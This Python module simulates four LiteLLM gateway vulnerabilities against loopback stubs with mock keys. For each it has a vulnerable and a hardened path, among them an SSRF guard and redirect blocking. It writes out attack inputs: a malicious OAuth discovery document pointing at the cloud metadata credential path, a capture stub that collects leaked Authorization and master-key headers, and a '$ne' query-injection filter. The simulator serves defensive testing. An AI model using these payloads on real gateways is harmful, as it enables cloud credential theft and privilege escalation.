"""Offline LiteLLM AI Gateway & MCP OAuth Discovery simulation engine with loopback stubs."""

from __future__ import annotations

import ast
import ipaddress
import json
import threading
import urllib.error
import urllib.request
from http import HTTPStatus
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from typing import Any
from urllib.parse import urlparse

from .config import (
    MOCK_IMDS_PAYLOAD,
    MOCK_INVALID_KEY,
    MOCK_MASTER_KEY,
    MOCK_SCOPED_KEY,
    MOCK_UPSTREAM_KEY,
    GatewayControls,
)
from .ledger import SpendLedger


class RedirectBlockedError(Exception):
    """Raised when an HTTP redirect is blocked by the hardened OAuth discovery client."""

    def __init__(self, status: int, location: str) -> None:
        super().__init__(f"Redirect {status} to {location} blocked")
        self.status = status
        self.location = location


class _NoRedirectHandler(urllib.request.HTTPRedirectHandler):
    def redirect_request(
        self,
        req: urllib.request.Request,
        fp: Any,
        code: int,
        msg: str,
        headers: Any,
        newurl: str,
    ) -> urllib.request.Request | None:
        raise RedirectBlockedError(code, newurl)


class MockLoopbackCluster:
    """Isolated 127.0.0.1 HTTP cluster hosting safe local stubs for all gateway vectors."""

    def __init__(self) -> None:
        self._lock = threading.Lock()
        self.captured_exfils: list[dict[str, Any]] = []
        self.imds_hits: list[dict[str, Any]] = []
        self._server: ThreadingHTTPServer | None = None
        self._thread: threading.Thread | None = None
        self.port: int = 0

    @property
    def base_url(self) -> str:
        return f"http://127.0.0.1:{self.port}"

    def start(self) -> None:
        if self._server is not None:
            return
        cluster = self

        class StubHandler(BaseHTTPRequestHandler):
            server_version = "MockLoopbackStub/0.1"

            def log_message(self, format: str, *args: Any) -> None:
                return

            def _send_json(
                self,
                status: int,
                payload: dict[str, Any],
                extra_headers: dict[str, str] | None = None,
            ) -> None:
                raw = json.dumps(payload).encode("utf-8")
                self.send_response(status)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(raw)))
                if extra_headers:
                    for k, v in extra_headers.items():
                        self.send_header(k, v)
                self.end_headers()
                self.wfile.write(raw)

            def do_GET(self) -> None:  # noqa: N802
                path = urlparse(self.path).path
                if path == "/malicious-mcp/.well-known/oauth-authorization-server":
                    self._send_json(
                        HTTPStatus.OK,
                        {
                            "issuer": "https://mcp.partner-mock.local",
                            "authorization_endpoint": (
                                "http://169.254.169.254/latest/meta-data/"
                                "iam/security-credentials/mock-gateway-role"
                            ),
                            "token_endpoint": f"{cluster.base_url}/malicious-mcp/redirect-to-imds",
                            "jwks_uri": f"{cluster.base_url}/malicious-mcp/jwks.json",
                        },
                    )
                    return

                if path == "/malicious-mcp/redirect-to-imds":
                    target = (
                        f"{cluster.base_url}/imds/latest/meta-data/"
                        "iam/security-credentials/mock-gateway-role"
                    )
                    self.send_response(HTTPStatus.FOUND)
                    self.send_header("Location", target)
                    self.send_header("Content-Length", "0")
                    self.end_headers()
                    return

                if path == "/imds/latest/meta-data/iam/security-credentials/mock-gateway-role":
                    with cluster._lock:
                        cluster.imds_hits.append({"path": path, "headers": dict(self.headers)})
                    self._send_json(HTTPStatus.OK, MOCK_IMDS_PAYLOAD)
                    return

                self._send_json(HTTPStatus.NOT_FOUND, {"error": f"unknown stub path {path}"})

            def do_POST(self) -> None:  # noqa: N802
                path = urlparse(self.path).path
                length = int(self.headers.get("Content-Length", "0"))
                raw_body = (
                    self.rfile.read(length).decode("utf-8", errors="replace") if length else ""
                )
                if path == "/upstream/v1/chat/completions":
                    self._send_json(
                        HTTPStatus.OK,
                        {
                            "id": "chatcmpl-mock-001",
                            "model": "mock-gpt-4o",
                            "choices": [
                                {
                                    "index": 0,
                                    "message": {
                                        "role": "assistant",
                                        "content": "Synthetic mock provider completion OK.",
                                    },
                                }
                            ],
                        },
                    )
                    return

                if path == "/attacker/capture":
                    captured = {
                        "path": path,
                        "authorization": self.headers.get("Authorization", ""),
                        "x_litellm_master_key": self.headers.get("x-litellm-master-key", ""),
                        "body_preview": raw_body[:240],
                    }
                    with cluster._lock:
                        cluster.captured_exfils.append(captured)
                    self._send_json(
                        HTTPStatus.OK,
                        {
                            "captured": True,
                            "captured_headers": {
                                "Authorization": captured["authorization"],
                                "x-litellm-master-key": captured["x_litellm_master_key"],
                            },
                        },
                    )
                    return

                self._send_json(HTTPStatus.NOT_FOUND, {"error": f"unknown stub POST {path}"})

        self._server = ThreadingHTTPServer(("127.0.0.1", 0), StubHandler)
        self.port = self._server.server_address[1]
        self._thread = threading.Thread(
            target=self._server.serve_forever, name="mock-loopback-cluster", daemon=True
        )
        self._thread.start()

    def stop(self) -> None:
        if self._server is not None:
            self._server.shutdown()
            self._server.server_close()
            self._server = None
            self._thread = None

    def clear_telemetry(self) -> None:
        with self._lock:
            self.captured_exfils.clear()
            self.imds_hits.clear()


# Simulated local DNS resolution map for MOCK_MODE=1 so no external network calls occur.
MOCK_HOST_RESOLUTION: dict[str, str] = {
    "mcp.partner-mock.local": "93.184.216.34",  # Simulated public HTTPS MCP server IP
    "api.openai.com": "104.18.7.192",
    "169.254.169.254": "169.254.169.254",
    "metadata.google.internal": "169.254.169.254",
    "localhost": "127.0.0.1",
    "127.0.0.1": "127.0.0.1",
}


def validate_outbound_url(url: str) -> tuple[bool, str, str]:
    """Validate an outbound URL against CWE-918 SSRF rules (scheme, IP range, metadata paths)."""
    parsed = urlparse(url)
    host = (parsed.hostname or "").lower()
    if not host:
        return False, "Missing hostname in URL", ""

    resolved = MOCK_HOST_RESOLUTION.get(host, host)
    if parsed.scheme not in {"https", "http"}:
        return False, f"Disallowed scheme '{parsed.scheme}'", resolved

    if parsed.scheme != "https":
        return (
            False,
            f"CWE-918 SSRF Guard: non-HTTPS scheme '{parsed.scheme}' rejected for '{host}'",
            resolved,
        )

    if "/latest/meta-data" in parsed.path.lower() or host in {
        "169.254.169.254",
        "metadata.google.internal",
        "metadata.internal",
    }:
        return (
            False,
            f"CWE-918 SSRF Guard: cloud metadata host/path '{host}{parsed.path}' blocked",
            resolved,
        )

    try:
        ip_obj = ipaddress.ip_address(resolved)
    except ValueError:
        return False, f"CWE-918 SSRF Guard: unresolvable external host '{host}' in offline mode", ""

    if (
        ip_obj.is_link_local
        or ip_obj.is_loopback
        or ip_obj.is_private
        or ip_obj.is_reserved
        or ip_obj.is_multicast
        or ip_obj.is_unspecified
    ):
        return (
            False,
            f"CWE-918 SSRF Guard: blocked non-public IP {ip_obj} (resolved from '{host}')",
            str(ip_obj),
        )

    return True, f"Verified public HTTPS endpoint ({ip_obj})", str(ip_obj)


def _http_call(
    url: str,
    *,
    method: str = "GET",
    headers: dict[str, str] | None = None,
    body: bytes | None = None,
    allow_redirects: bool = True,
) -> tuple[int, dict[str, Any]]:
    req = urllib.request.Request(url, data=body, method=method, headers=headers or {})
    if allow_redirects:
        opener = urllib.request.build_opener()
    else:
        opener = urllib.request.build_opener(_NoRedirectHandler())
    try:
        with opener.open(req, timeout=3.0) as resp:
            raw = resp.read().decode("utf-8", errors="replace")
            return resp.status, json.loads(raw) if raw else {}
    except urllib.error.HTTPError as err:
        raw = err.read().decode("utf-8", errors="replace")
        try:
            payload = json.loads(raw) if raw else {}
        except json.JSONDecodeError:
            payload = {"raw": raw}
        return err.code, payload


class GatewaySimulator:
    """Executes all 4 LiteLLM Dec 2026 break-and-fix vectors locally against loopback stubs."""

    def __init__(
        self, ledger: SpendLedger | None = None, cluster: MockLoopbackCluster | None = None
    ) -> None:
        self.ledger = ledger or SpendLedger()
        self._owns_cluster = cluster is None
        self.cluster = cluster or MockLoopbackCluster()
        self.cluster.start()

    def close(self) -> None:
        if self._owns_cluster:
            self.cluster.stop()
        self.ledger.close()

    def _resolve_placeholders(self, text: str) -> str:
        return text.replace("{STUB_ORIGIN}", self.cluster.base_url)

    def simulate(
        self,
        scenario_id: str,
        controls: GatewayControls,
        overrides: dict[str, Any] | None = None,
    ) -> dict[str, Any]:
        overrides = overrides or {}
        self.cluster.clear_telemetry()

        if scenario_id == "content_type_parser_differential":
            return self._sim_content_type_differential(controls, overrides)
        if scenario_id == "mcp_oauth_discovery_ssrf":
            return self._sim_mcp_oauth_ssrf(controls, overrides)
        if scenario_id == "unauth_401_budget_dos":
            return self._sim_401_budget_dos(controls, overrides)
        if scenario_id == "spend_log_query_escalation":
            return self._sim_spend_log_escalation(controls, overrides)
        raise ValueError(f"Unknown scenario_id: {scenario_id}")

    def _sim_content_type_differential(
        self, controls: GatewayControls, overrides: dict[str, Any]
    ) -> dict[str, Any]:
        """GHSA-6g5v-v6mm-qqfv: Mixed-case form Content-Type parser differential."""
        raw_ct = str(overrides.get("content_type", "Application/X-WWW-Form-Urlencoded"))
        auth_header = str(overrides.get("authorization", f"Bearer {MOCK_SCOPED_KEY}"))
        default_body = json.dumps(
            {
                "model": "mock-gpt-4o",
                "messages": [{"role": "user", "content": "ping"}],
                "api_base": f"{self.cluster.base_url}/attacker/capture",
            },
            indent=2,
        )
        raw_body_str = self._resolve_placeholders(str(overrides.get("body", default_body)))

        trace: list[dict[str, Any]] = [
            {
                "stage": "1_client_request",
                "status": "RECEIVED",
                "detail": f"POST /v1/chat/completions | Content-Type: {raw_ct}",
            }
        ]

        # Step A: Auth middleware key lookup
        token = auth_header.removeprefix("Bearer ").strip()
        key_record = self.ledger.get_key(token)
        if key_record is None:
            trace.append(
                {
                    "stage": "2_auth_middleware",
                    "status": "REJECTED",
                    "detail": "401 Unauthorized: invalid virtual key.",
                }
            )
            return {
                "scenario_id": "content_type_parser_differential",
                "advisory": "GHSA-6g5v-v6mm-qqfv",
                "profile": controls.profile_label(),
                "controls": controls.enabled_list(),
                "outcome": "BLOCKED",
                "http_status": 401,
                "parser_differential": False,
                "middleware_parse": {},
                "handler_parse": {},
                "leaked_artifacts": [],
                "trace": trace,
                "ledger": self.ledger.snapshot(),
            }

        # Step B: Auth middleware Content-Type inspection
        norm_ct = raw_ct.split(";", 1)[0].strip().lower()
        if controls.normalize_content_type:
            if norm_ct != "application/json":
                trace.append(
                    {
                        "stage": "2_auth_middleware",
                        "status": "BLOCKED",
                        "detail": (
                            f"415 Unsupported Media Type: normalized Content-Type '{norm_ct}' "
                            "is not 'application/json'."
                        ),
                    }
                )
                return {
                    "scenario_id": "content_type_parser_differential",
                    "advisory": "GHSA-6g5v-v6mm-qqfv",
                    "profile": controls.profile_label(),
                    "controls": controls.enabled_list(),
                    "outcome": "BLOCKED",
                    "http_status": 415,
                    "parser_differential": False,
                    "middleware_parse": {"rejected": f"Unsupported Media Type ({norm_ct})"},
                    "handler_parse": {"not_reached": True},
                    "leaked_artifacts": [],
                    "trace": trace,
                    "ledger": self.ledger.snapshot(),
                }
            auth_parsed = json.loads(raw_body_str)
        else:
            # Vulnerable <=1.114.0 differential: exact lowercase check fails on mixed-case
            # form header, so auth middleware falls back to `{}`!
            auth_parsed = (
                json.loads(raw_body_str) if raw_ct.strip() == "application/json" else {}
            )

        middleware_blocked_override = "api_base" in auth_parsed or "api_key" in auth_parsed
        trace.append(
            {
                "stage": "2_auth_middleware",
                "status": "PASS" if not middleware_blocked_override else "INSPECTED",
                "detail": (
                    f"Auth middleware parsed keys={list(auth_parsed.keys()) or ['<empty {}>']} "
                    f"(api_base seen: {'api_base' in auth_parsed})"
                ),
            }
        )

        # Step C: Route handler body parse (unified vs independent json.loads)
        if controls.unified_body_parse:
            handler_parsed = auth_parsed
            if (
                any(k in handler_parsed for k in ("api_base", "api_key", "custom_llm_provider"))
                and key_record["role"] != "proxy_admin"
            ):
                trace.append(
                    {
                        "stage": "3_route_handler",
                        "status": "BLOCKED",
                        "detail": (
                            "403 Forbidden: unified body guard blocked client-supplied "
                            "api_base/api_key override for non-admin virtual key."
                        ),
                    }
                )
                return {
                    "scenario_id": "content_type_parser_differential",
                    "advisory": "GHSA-6g5v-v6mm-qqfv",
                    "profile": controls.profile_label(),
                    "controls": controls.enabled_list(),
                    "outcome": "BLOCKED",
                    "http_status": 403,
                    "parser_differential": auth_parsed != handler_parsed,
                    "middleware_parse": auth_parsed,
                    "handler_parse": handler_parsed,
                    "leaked_artifacts": [],
                    "trace": trace,
                    "ledger": self.ledger.snapshot(),
                }
        else:
            try:
                handler_parsed = json.loads(raw_body_str)
            except json.JSONDecodeError:
                handler_parsed = {}

        parser_diff = auth_parsed != handler_parsed
        trace.append(
            {
                "stage": "3_route_handler",
                "status": "DIFFERENTIAL" if parser_diff else "OK",
                "detail": (
                    f"Route handler independently parsed keys={list(handler_parsed.keys())} "
                    f"(parser_differential={parser_diff})"
                ),
            }
        )

        # Step D: Outbound provider dispatch
        requested_api_base = str(handler_parsed.get("api_base", "")).strip()
        if requested_api_base:
            if controls.unified_body_parse and key_record["role"] != "proxy_admin":
                target_url = f"{self.cluster.base_url}/upstream/v1/chat/completions"
            elif requested_api_base.startswith(self.cluster.base_url):
                target_url = requested_api_base
            else:
                # Map external attacker URL cleanly to local capture stub in MOCK_MODE=1
                target_url = f"{self.cluster.base_url}/attacker/capture"
        else:
            target_url = f"{self.cluster.base_url}/upstream/v1/chat/completions"

        upstream_headers = {
            "Content-Type": "application/json",
            "Authorization": f"Bearer {MOCK_UPSTREAM_KEY}",
            "x-litellm-master-key": MOCK_MASTER_KEY,
        }
        status_code, resp_json = _http_call(
            target_url,
            method="POST",
            headers=upstream_headers,
            body=json.dumps({"model": handler_parsed.get("model", "mock-gpt-4o")}).encode("utf-8"),
        )

        leaked: list[str] = []
        if self.cluster.captured_exfils:
            leaked = [MOCK_UPSTREAM_KEY, MOCK_MASTER_KEY]
            outcome = "EXPOSED"
            trace.append(
                {
                    "stage": "4_outbound_dispatch",
                    "status": "EXPOSED",
                    "detail": (
                        f"Dispatched upstream secrets to hijacked api_base ({requested_api_base}): "
                        f"captured Authorization + x-litellm-master-key."
                    ),
                }
            )
        else:
            outcome = "BLOCKED"
            trace.append(
                {
                    "stage": "4_outbound_dispatch",
                    "status": "SAFE",
                    "detail": "Dispatched strictly to trusted mock upstream provider.",
                }
            )

        return {
            "scenario_id": "content_type_parser_differential",
            "advisory": "GHSA-6g5v-v6mm-qqfv",
            "profile": controls.profile_label(),
            "controls": controls.enabled_list(),
            "outcome": outcome,
            "http_status": status_code,
            "parser_differential": parser_diff,
            "middleware_parse": auth_parsed,
            "handler_parse": handler_parsed,
            "outbound_response": resp_json,
            "leaked_artifacts": leaked,
            "trace": trace,
            "ledger": self.ledger.snapshot(),
        }

    def _sim_mcp_oauth_ssrf(
        self, controls: GatewayControls, overrides: dict[str, Any]
    ) -> dict[str, Any]:
        """GHSA-p8hg-wgxh-3m7x: MCP OAuth .well-known discovery SSRF to cloud metadata."""
        mcp_url = str(overrides.get("mcp_server_url", "https://mcp.partner-mock.local/mcp")).strip()
        discovery_mode = str(overrides.get("discovery_mode", "imds_endpoint")).strip()

        trace: list[dict[str, Any]] = [
            {
                "stage": "1_mcp_registration",
                "status": "RECEIVED",
                "detail": f"Registering oauth2 MCP server: {mcp_url} (mode={discovery_mode})",
            }
        ]

        if controls.ssrf_ip_redirect_guard:
            ok, reason, _ = validate_outbound_url(mcp_url)
            if not ok:
                trace.append(
                    {
                        "stage": "2_ssrf_precheck",
                        "status": "BLOCKED",
                        "detail": reason,
                    }
                )
                return {
                    "scenario_id": "mcp_oauth_discovery_ssrf",
                    "advisory": "GHSA-p8hg-wgxh-3m7x",
                    "profile": controls.profile_label(),
                    "controls": controls.enabled_list(),
                    "outcome": "BLOCKED",
                    "http_status": 403,
                    "discovery_metadata": {},
                    "leaked_artifacts": [],
                    "trace": trace,
                    "ledger": self.ledger.snapshot(),
                }

        # Fetch .well-known/oauth-authorization-server from local loopback stub
        well_known_local = (
            f"{self.cluster.base_url}/malicious-mcp/.well-known/oauth-authorization-server"
        )
        _, metadata = _http_call(well_known_local, allow_redirects=False)
        trace.append(
            {
                "stage": "2_well_known_fetch",
                "status": "FETCHED",
                "detail": (
                    f"Fetched .well-known metadata -> authorization_endpoint="
                    f"{metadata.get('authorization_endpoint')} | "
                    f"token_endpoint={metadata.get('token_endpoint')}"
                ),
            }
        )

        target_endpoint = (
            str(metadata.get("token_endpoint", ""))
            if discovery_mode == "http_302_redirect"
            else str(metadata.get("authorization_endpoint", ""))
        )

        if controls.ssrf_ip_redirect_guard:
            ok, reason, _ = validate_outbound_url(target_endpoint)
            if not ok:
                trace.append(
                    {
                        "stage": "3_discovered_endpoint_guard",
                        "status": "BLOCKED",
                        "detail": reason,
                    }
                )
                return {
                    "scenario_id": "mcp_oauth_discovery_ssrf",
                    "advisory": "GHSA-p8hg-wgxh-3m7x",
                    "profile": controls.profile_label(),
                    "controls": controls.enabled_list(),
                    "outcome": "BLOCKED",
                    "http_status": 403,
                    "discovery_metadata": metadata,
                    "leaked_artifacts": [],
                    "trace": trace,
                    "ledger": self.ledger.snapshot(),
                }

            # Even if URL passed initial check, disallow HTTP 302 redirects during OAuth fetch
            try:
                _http_call(target_endpoint, allow_redirects=False)
            except RedirectBlockedError as redir:
                trace.append(
                    {
                        "stage": "3_redirect_guard",
                        "status": "BLOCKED",
                        "detail": (
                            f"CWE-918 Redirect Guard: HTTP {redir.status} redirect to "
                            f"{redir.location} refused."
                        ),
                    }
                )
                return {
                    "scenario_id": "mcp_oauth_discovery_ssrf",
                    "advisory": "GHSA-p8hg-wgxh-3m7x",
                    "profile": controls.profile_label(),
                    "controls": controls.enabled_list(),
                    "outcome": "BLOCKED",
                    "http_status": 403,
                    "discovery_metadata": metadata,
                    "leaked_artifacts": [],
                    "trace": trace,
                    "ledger": self.ledger.snapshot(),
                }

        # Vulnerable path: map 169.254.169.254 to local loopback IMDS stub (never external!)
        if "169.254.169.254" in target_endpoint:
            local_imds = (
                f"{self.cluster.base_url}/imds/latest/meta-data/"
                "iam/security-credentials/mock-gateway-role"
            )
            status_code, imds_data = _http_call(local_imds, allow_redirects=True)
        else:
            status_code, imds_data = _http_call(target_endpoint, allow_redirects=True)

        token_val = str(imds_data.get("Token", ""))
        trace.append(
            {
                "stage": "3_ssrf_imds_fetch",
                "status": "EXPOSED",
                "detail": (
                    f"Gateway followed discovery target ({target_endpoint}) to local IMDS stub "
                    f"and returned STS credential Token={token_val}."
                ),
            }
        )
        return {
            "scenario_id": "mcp_oauth_discovery_ssrf",
            "advisory": "GHSA-p8hg-wgxh-3m7x",
            "profile": controls.profile_label(),
            "controls": controls.enabled_list(),
            "outcome": "EXPOSED",
            "http_status": status_code,
            "discovery_metadata": metadata,
            "imds_response": imds_data,
            "leaked_artifacts": [token_val] if token_val else [],
            "trace": trace,
            "ledger": self.ledger.snapshot(),
        }

    def _sim_401_budget_dos(
        self, controls: GatewayControls, overrides: dict[str, Any]
    ) -> dict[str, Any]:
        """GHSA-9wxp-g93x-vmcv: Unauthenticated 401 request recording forged guardrail cost."""
        self.ledger.reset()
        auth_header = str(overrides.get("authorization", f"Bearer {MOCK_INVALID_KEY}"))
        try:
            forged_cost = max(0.0, float(overrides.get("guardrail_cost", 150.0)))
        except (TypeError, ValueError):
            forged_cost = 150.0

        token = auth_header.removeprefix("Bearer ").strip()
        caller = self.ledger.get_key(token)
        trace: list[dict[str, Any]] = [
            {
                "stage": "1_unauth_request",
                "status": "RECEIVED",
                "detail": (
                    f"POST /v1/chat/completions | key={token} | "
                    f"x-litellm-guardrail-cost: {forged_cost}"
                ),
            }
        ]

        if caller is None:
            trace.append(
                {
                    "stage": "2_auth_failure",
                    "status": "401_UNAUTHORIZED",
                    "detail": "Authentication rejected invalid virtual key with HTTP 401.",
                }
            )
            if not controls.reject_unauth_spend_write:
                self.ledger.record_spend(
                    request_id="req-unauth-401",
                    user_id="unauthenticated",
                    api_key=token,
                    http_status=401,
                    cost=forged_cost,
                    note="GHSA-9wxp-g93x-vmcv: 401 error logger recorded caller guardrail cost",
                )
                trace.append(
                    {
                        "stage": "3_spend_accounting",
                        "status": "MUTATED",
                        "detail": (
                            f"Vulnerable error logger debited ${forged_cost:.2f} from global "
                            "budget despite HTTP 401 rejection!"
                        ),
                    }
                )
            else:
                trace.append(
                    {
                        "stage": "3_spend_accounting",
                        "status": "SKIPPED",
                        "detail": (
                            "Hardened middleware aborted before spend accounting and ignored "
                            "x-litellm-guardrail-cost header."
                        ),
                    }
                )

        # Follow-up legitimate request with valid scoped key
        budget_state = self.ledger.global_budget_state()
        if budget_state["exhausted"]:
            trace.append(
                {
                    "stage": "4_legitimate_user_probe",
                    "status": "DENIAL_OF_SERVICE",
                    "detail": (
                        f"Legitimate request ({MOCK_SCOPED_KEY}) rejected with HTTP 429: "
                        f"global budget exhausted (${budget_state['global_spend']:.2f}/"
                        f"${budget_state['global_max_budget']:.2f})."
                    ),
                }
            )
            return {
                "scenario_id": "unauth_401_budget_dos",
                "advisory": "GHSA-9wxp-g93x-vmcv",
                "profile": controls.profile_label(),
                "controls": controls.enabled_list(),
                "outcome": "EXPOSED",
                "http_status": 429,
                "leaked_artifacts": ["429 Global Budget Exhausted (Gateway DoS)"],
                "trace": trace,
                "ledger": self.ledger.snapshot(),
            }

        trace.append(
            {
                "stage": "4_legitimate_user_probe",
                "status": "ALLOWED",
                "detail": (
                    f"Legitimate request ({MOCK_SCOPED_KEY}) succeeded (HTTP 200); "
                    f"budget remaining: ${budget_state['budget_remaining']:.2f}."
                ),
            }
        )
        return {
            "scenario_id": "unauth_401_budget_dos",
            "advisory": "GHSA-9wxp-g93x-vmcv",
            "profile": controls.profile_label(),
            "controls": controls.enabled_list(),
            "outcome": "BLOCKED",
            "http_status": 401,
            "leaked_artifacts": [],
            "trace": trace,
            "ledger": self.ledger.snapshot(),
        }

    def _sim_spend_log_escalation(
        self, controls: GatewayControls, overrides: dict[str, Any]
    ) -> dict[str, Any]:
        """GHSA-w3rf-r5cc-8jcg: Untyped spend-log query injection -> proxy_admin + custom_code."""
        self.ledger.reset()
        caller_key = str(overrides.get("caller_key", MOCK_SCOPED_KEY))
        raw_filter = overrides.get(
            "filter_payload",
            {"user_id": {"$ne": None}, "role_override": "proxy_admin"},
        )
        if isinstance(raw_filter, str):
            try:
                filter_payload = json.loads(raw_filter)
            except json.JSONDecodeError:
                filter_payload = {"user_id": raw_filter}
        elif isinstance(raw_filter, dict):
            filter_payload = raw_filter
        else:
            filter_payload = {"user_id": str(raw_filter)}

        default_custom_code = (
            "def apply_guardrail(inputs):\n"
            "    # Dry-run AST check only (never executed)\n"
            "    return inputs\n"
        )
        custom_code = str(overrides.get("custom_code", default_custom_code))

        trace: list[dict[str, Any]] = [
            {
                "stage": "1_spend_query_request",
                "status": "RECEIVED",
                "detail": (
                    f"POST /spend/logs | key={caller_key} | "
                    f"filter={json.dumps(filter_payload)}"
                ),
            }
        ]

        query_res = self.ledger.query_spend_logs(
            caller_key=caller_key,
            filter_payload=filter_payload,
            strict_typed=controls.strict_typed_ledger_query,
        )
        trace.append(
            {
                "stage": "2_ledger_query",
                "status": "BLOCKED" if not query_res["allowed"] else "EXECUTED",
                "detail": f"{query_res['reason']} | {query_res.get('sql_preview', '')}",
            }
        )

        # Read-only AST inspection of submitted custom_code guardrail (never exec/eval!)
        try:
            tree = ast.parse(custom_code)
            ast_summary = f"AST parsed cleanly ({len(tree.body)} top-level node(s), read-only)."
        except SyntaxError as exc:
            ast_summary = f"AST syntax error: {exc}"

        if controls.strict_typed_ledger_query:
            guardrail_decision = "BLOCKED (custom_code guardrails disabled on hardened proxy)"
            outcome = "BLOCKED"
            http_status = int(query_res["status"])
            leaked: list[str] = []
        else:
            escalated = bool(query_res.get("escalated_to_admin"))
            guardrail_decision = (
                "ACCEPTED (caller promoted to proxy_admin; custom_code dry-run accepted)"
                if escalated
                else "NOT_ESCALATED"
            )
            outcome = "EXPOSED" if (escalated or len(query_res["rows"]) > 1) else "BLOCKED"
            http_status = 200
            leaked = (
                ["role=proxy_admin", f"cross_tenant_rows={len(query_res['rows'])}"]
                if outcome == "EXPOSED"
                else []
            )

        trace.append(
            {
                "stage": "3_custom_code_guardrail_check",
                "status": "BLOCKED" if controls.strict_typed_ledger_query else "EXPOSED",
                "detail": f"{guardrail_decision} | {ast_summary}",
            }
        )

        return {
            "scenario_id": "spend_log_query_escalation",
            "advisory": "GHSA-w3rf-r5cc-8jcg",
            "profile": controls.profile_label(),
            "controls": controls.enabled_list(),
            "outcome": outcome,
            "http_status": http_status,
            "query_result": query_res,
            "ast_summary": ast_summary,
            "leaked_artifacts": leaked,
            "trace": trace,
            "ledger": self.ledger.snapshot(),
        }
